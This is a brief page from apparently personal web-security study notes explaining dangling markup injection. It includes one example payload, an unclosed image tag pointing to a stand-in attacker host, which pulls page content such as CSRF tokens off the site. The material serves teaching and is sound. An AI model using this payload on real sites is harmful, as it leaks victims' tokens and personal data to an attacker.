[Home](../README.md) / [All topics](README.md) / Browser attacks

# Dangling markup injection

> **In plain words:** An unfinished HTML tag swallows part of the page and sends it away.

## What it is

This technique captures data from a page when full XSS is not possible, for example because of filters or CSP.

## How it works

1. The app does not filter `>` or `"`, so an attacker can leave the attribute with `">`.
2. The attacker adds an image tag and does not close its address:

```html
"><img src='//attacker-website.com?
```

3. The browser keeps reading until the next single quote.
4. Everything in between becomes part of the URL and is sent to the attacker.

The captured text may include CSRF tokens, emails or financial data.

## When images are blocked

A strict policy may stop images. An attacker can still use a link that the victim has to click. See PortSwigger's [research on evading CSP](https://portswigger.net/research/evading-csp-with-dom-based-dangling-markup).

*My notes name the lab "Reflected XSS protected by very strict CSP, with dangling markup attack", but its steps are not written yet.*

---

Previous: [Content Security Policy (CSP)](21-content-security-policy.md) | Next: [Cross-site request forgery (CSRF)](23-csrf.md)
